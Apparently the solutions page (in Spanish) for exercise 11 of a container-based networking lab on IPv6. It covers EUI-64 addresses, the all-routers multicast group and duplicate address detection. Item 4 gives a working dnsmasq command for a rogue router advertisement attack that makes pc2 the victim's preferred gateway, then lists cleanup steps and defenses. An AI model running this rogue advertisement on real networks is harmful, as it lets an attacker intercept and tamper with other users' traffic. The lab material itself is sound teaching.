# Soluciones · 11

Las MAC y las direcciones que salen de ellas cambian en cada máquina: copia las tuyas.

**1.**
```console
$ podman exec rl-pc2 ip link show eth0
2: eth0@if161: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP mode DEFAULT group default qlen 1000
    link/ether 4e:52:ef:56:b3:b5 brd ff:ff:ff:ff:ff:ff link-netnsid 0
```

A mano: `4e:52:ef` · `ff:fe` · `56:b3:b5`. El primer byte, `4e` = `0100 1110`, con el bit `02` invertido queda `0100 1100` = `4c`. Resultado: `2001:db8:10:1:4c52:efff:fe56:b3b5`.

Para comprobarlo, enciende `autoconf` en `pc2`. El router se anuncia cada pocos minutos; para no esperar, reinicia `dnsmasq` en el router, que al arrancar envía varios anuncios seguidos:

```console
$ podman exec rl-pc2 sysctl -w net.ipv6.conf.eth0.autoconf=1
net.ipv6.conf.eth0.autoconf = 1
$ podman exec rl-router pkill dnsmasq
$ podman exec rl-router dnsmasq --conf-file=/etc/ra.conf
$ sleep 5
$ podman exec rl-pc2 ip -6 -br addr show dev eth0
eth0@if161       UP             2001:db8:10:1:4c52:efff:fe56:b3b5/64 fe80::4c52:efff:fe56:b3b5/64
$ podman exec rl-pc2 sysctl -w net.ipv6.conf.eth0.autoconf=0
net.ipv6.conf.eth0.autoconf = 0
$ podman exec rl-pc2 ip -6 addr flush dev eth0 scope global
```

**2.**
```console
$ podman exec rl-pc1 ping -c1 ff02::2%eth0
PING ff02::2%eth0 (ff02::2%eth0) 56 data bytes
64 bytes from fe80::b0cf:c5ff:fe8a:a988%eth0: icmp_seq=1 ttl=64 time=0.136 ms

--- ff02::2%eth0 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.136/0.136/0.136/0.000 ms
```
`ff02::2` es «todos los routers del enlace». Solo contesta el router: es el único que tiene `forwarding` encendido, y Linux solo se apunta a ese grupo cuando reenvía. Así un equipo puede encontrar los routers de su red sin saber nada de ellos, y eso es justo lo que hace al conectarse: envía un *Router Solicitation* a `ff02::2`, y el router le contesta con un anuncio sin esperar al siguiente.

**3.**
```console
$ podman exec rl-pc2 ip addr add 2001:db8:10:1:6c60:edff:fef3:4ebf/64 dev eth0
$ sleep 2
$ podman exec rl-pc2 ip -6 addr show dev eth0 scope global
2: eth0@if161: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default qlen 1000 link-netnsid 0
    inet6 2001:db8:10:1:6c60:edff:fef3:4ebf/64 scope global dadfailed tentative
       valid_lft forever preferred_lft forever
$ podman exec rl-pc2 ip addr del 2001:db8:10:1:6c60:edff:fef3:4ebf/64 dev eth0
```
`dadfailed tentative`: antes de usar la dirección, `pc2` preguntó con un *Neighbor Solicitation* si alguien la tenía, y `pc1` contestó. La dirección se queda provisional para siempre y `pc2` no la usa. En IPv4 no hay nada parecido de serie: dos equipos con la misma IP se pelean, y cada vecino acaba hablando con el último que contestó a su ARP.

**4.**
```console
$ podman exec rl-pc2 ip addr add 2001:db8:bad::20/64 dev eth0
$ sleep 2
$ podman exec rl-pc2 dnsmasq --port=0 --enable-ra --interface=eth0 --dhcp-range=::,constructor:eth0,ra-only,64 --ra-param=eth0,high,10
$ sleep 5
$ podman exec rl-pc1 ip -6 -br addr show dev eth0
eth0@if160       UP             2001:db8:bad:0:6c60:edff:fef3:4ebf/64 2001:db8:10:1:6c60:edff:fef3:4ebf/64 fe80::6c60:edff:fef3:4ebf/64
$ podman exec rl-pc1 ip -6 route show default
default via fe80::b0cf:c5ff:fe8a:a988 dev eth0 proto ra metric 1024 expires 1795sec hoplimit 64 pref medium
default via fe80::4c52:efff:fe56:b3b5 dev eth0 proto ra metric 1024 expires 1795sec hoplimit 64 pref high
$ podman exec rl-pc1 ip -6 route get 2001:db8:ffff::1
2001:db8:ffff::1 from :: via fe80::4c52:efff:fe56:b3b5 dev eth0 proto ra src 2001:db8:bad:0:6c60:edff:fef3:4ebf metric 1024 hoplimit 64 pref high
```

```anatomia
dnsmasq --port=0 --enable-ra --interface=eth0 --dhcp-range=::,constructor:eth0,ra-only,64 --ra-param=eth0,high,10
--port=0                     → sin DNS
--enable-ra                  → enviar anuncios de router
--interface=eth0             → solo por eth0
--dhcp-range=::,constructor:eth0,ra-only,64 → anunciar para SLAAC el /64 que tenga eth0: 2001:db8:bad::/64
--ra-param=eth0,high,10       → en eth0, con preferencia de router alta y un anuncio cada 10 segundos
```

El `sleep 2` antes de `dnsmasq` deja pasar el DAD de la dirección nueva de `pc2`. Si `dnsmasq` arranca antes, tarda bastante más en enviar el primer anuncio.

`pc1` aceptó el anuncio de `pc2` sin hacer preguntas: ahora tiene una dirección en la red falsa y dos rutas por defecto. Gana la de `pref high`: todo el tráfico IPv6 de `pc1` hacia fuera de la LAN pasa ahora por `pc2`, que puede leerlo, cambiarlo o tirarlo. Es el mismo ataque que el DHCP falso del ejercicio 08, pero más fácil: no hay que contestar antes que nadie, basta con anunciarse con más preferencia. Y funciona aunque la red «no use IPv6».

Para deshacerlo:

```console
$ podman exec rl-pc2 pkill dnsmasq
$ podman exec rl-pc2 ip addr del 2001:db8:bad::20/64 dev eth0
$ podman exec rl-pc1 ip -6 addr del 2001:db8:bad:0:6c60:edff:fef3:4ebf/64 dev eth0
$ podman exec rl-pc1 ip -6 route del default via fe80::4c52:efff:fe56:b3b5 dev eth0
$ podman exec rl-pc1 ip -6 route show default
default via fe80::b0cf:c5ff:fe8a:a988 dev eth0 proto ra metric 1024 expires 1794sec hoplimit 64 pref medium
```

Si solo paras `dnsmasq` en `pc2`, la dirección y la ruta falsas duran hasta que caduquen (30 minutos, el tiempo que anunciaba). Defensas: **RA Guard** en el switch (solo el puerto del router puede enviar anuncios) y, en los equipos que no deban configurarse solos, `sysctl -w net.ipv6.conf.eth0.accept_ra=0`.
